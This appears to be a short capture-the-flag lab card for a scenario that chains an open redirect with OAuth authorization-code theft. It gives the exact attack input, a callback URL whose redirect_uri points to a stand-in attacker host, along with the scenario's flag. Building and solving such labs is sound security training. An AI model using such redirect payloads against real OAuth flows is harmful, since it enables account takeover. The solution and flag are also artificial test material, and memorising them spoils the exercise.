# Scenario 145 — Open redirect chained with OAuth code theft

**Port:** 8145 · **Difficulty:** hard · **Mode:** black-box · **Vuln:** OPEN-REDIR-OAUTH

Submit `http://127.0.0.1:80/oauth/cb?redirect_uri=http://attacker/`.

## Flag
`FLAG{cbe78ac219b8d9bcbdc995db524d0262}`
